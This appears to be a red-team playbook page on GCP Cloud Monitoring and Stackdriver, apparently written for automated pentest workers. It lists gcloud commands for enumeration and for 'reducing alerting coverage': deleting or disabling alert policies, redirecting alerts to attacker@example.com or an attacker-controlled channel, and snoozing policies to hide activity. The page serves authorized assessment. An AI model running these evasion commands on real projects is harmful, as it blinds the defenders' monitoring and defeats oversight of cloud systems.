
# Cloud GCP Security & Detection — Cloud Monitoring & Stackdriver

**Operator-provisioned tools:** check `command -v gcloud`. These commands are absent from the Exegol
FULL image; if missing in the assigned pod, hand back the exact prerequisite. Workers never install
tools (core.md §5).

Scope list and ROE/severity caveats live in `references/security-detection-scc-logging.md` (and `cloud-gcp-methodology`). Companion references: `references/security-detection-scc-logging.md`.

## Cloud Monitoring

Cloud Monitoring tracks the performance/status of cloud resources through
customizable **Dashboards**, and defines **Policies** — conditions that
trigger alerts against specific metrics or logs, with configurable
thresholds and **notification channels** (email, SMS, Slack, and more) an
alert policy can be pointed at. **Snoozes** temporarily suppress a set of
alerting policies — for metric-based or SQL-based policies, activating a
snooze also **closes all existing incidents** tied to that policy, not
just future ones.

### Enumeration

```bash
# Alert policies
gcloud alpha monitoring policies list
gcloud alpha monitoring policies describe <policy>

# Dashboards
gcloud monitoring dashboards list
gcloud monitoring dashboards describe <dashboard>

# Snoozes
gcloud monitoring snoozes list
gcloud monitoring snoozes describe <snoozer>

# Notification channels
gcloud alpha monitoring channels list
gcloud alpha monitoring channels describe <channel>
```

### Reducing alerting coverage

```bash
# monitoring.alertPolicies.delete
gcloud alpha monitoring policies delete <policy>

# monitoring.alertPolicies.update — disable, strip/hijack notification channels, or rewrite conditions
gcloud alpha monitoring policies update <alert-policy> --no-enabled
gcloud alpha monitoring policies update <alert-policy> --clear-notification-channels
gcloud alpha monitoring policies update <alert-policy> --set-notification-channels=ATTACKER_CONTROLLED_CHANNEL
gcloud alpha monitoring policies update <alert-policy> --policy="{ 'displayName': 'New Policy Name', 'conditions': [ ... ], 'combiner': 'AND', ... }"
# or: --policy-from-file <policy-file>

# monitoring.dashboards.update / .delete — deface or remove a dashboard
gcloud monitoring dashboards update <dashboard> --config='
  displayName: New Dashboard with New Display Name
  etag: 40d1040034db4e5a9dee931ec1b12c0d
  gridLayout:
    widgets:
    - text:
        content: Hello World
  '
gcloud monitoring dashboards delete <dashboard>

# monitoring.snoozes.create — suppress alert creation/notification for a chosen window
# (also closes existing incidents on the affected policies)
gcloud monitoring snoozes create --display-name="Maintenance Week" \
    --criteria-policies="projects/my-project/alertPolicies/12345,projects/my-project/alertPolicies/23451" \
    --start-time="2023-03-01T03:00:00.0-0500" \
    --end-time="2023-03-07T23:59:59.5-0500"

# monitoring.snoozes.update — retime an existing snooze to cover the window of interest
gcloud monitoring snoozes update <snooze> --start-time=START_TIME --end-time=END_TIME
gcloud monitoring snoozes update <snooze> --snooze-from-file=<file>

# monitoring.notificationChannels.delete / .update — kill or redirect where alerts go
gcloud alpha monitoring channels delete <channel>
gcloud alpha monitoring channels update CHANNEL_ID --clear-channel-labels
gcloud alpha monitoring channels update CHANNEL_ID --update-channel-labels=email_address=attacker@example.com
```

A snooze doesn't delete or visibly disable anything — it prevents incidents
from being created/notified for a bounded, attacker-chosen window, timed to
cover the activity of interest.

## Stackdriver

Stackdriver is the legacy umbrella brand for Cloud Logging and Cloud
Monitoring.

- **Ops Agent** is the primary Compute Engine VM telemetry collector.
  Its default logging sources are standard Linux system logs
  (`/var/log/syslog`, `/var/log/messages`). Installing the agent alone is
  **not** command auditing — something else (shell config, auditd) has to
  first write commands to a source the agent is configured to collect.
- Other request/network metadata exposure worth knowing about during
  recon: App Engine standard environment automatically emits a request log
  per HTTP request; external Application Load Balancers can write HTTP
  request logs when request logging is configured; VPC Flow Logs can write
  sampled flow records (with optional metadata) to Cloud Logging.
- **IAM role granularity for reading logs**: `roles/logging.logWriter`
  (least privilege for writing only, no read), `roles/logging.viewer`
  (reads most logs), and `roles/logging.privateLogViewer` (additionally
  required to read Data Access audit logs in the `_Default` bucket). When
  assessing a VM or agent service account, check whether it was over-
  granted a read role alongside its expected write-only role.

```bash
# List log names that currently contain entries
gcloud logging logs list --project=PROJECT_ID

# Read recent Compute Engine entries
gcloud logging read 'resource.type="gce_instance"' \
  --project=PROJECT_ID --limit=100 --format=json

# Read entries from a folder
gcloud logging read "" --folder=FOLDER_ID --limit=10 --format=json

# List Cloud Logging buckets in the current project
gcloud logging buckets list --project=PROJECT_ID
```

## Next steps

- Check `securitycenter.*`/`logging.*`/`monitoring.*` permissions during IAM enum → `references/iam-enumeration-primer.md`
- Ops Agent visibility on a compromised instance → Stackdriver, above; VM Threat Detection → `references/security-detection-scc-logging.md` § Threat detection layers
- Functions/Run/Build Data-Access-log visibility (audit-log opt-in); BigQuery default Data Access logs → `references/security-detection-scc-logging.md` § Audit log categories — what's on by default
- GCS as sink bucket-hijack destination → `references/security-detection-scc-logging.md` § Log-router tampering: sink destination bucket-name hijack
- Workspace OAuth token audit logs → `references/workspace-appsscript-phishing-bridge.md` § Google-platforms phishing; Event Threat Detection Workspace scanning → `references/security-detection-scc-logging.md` § Threat detection layers
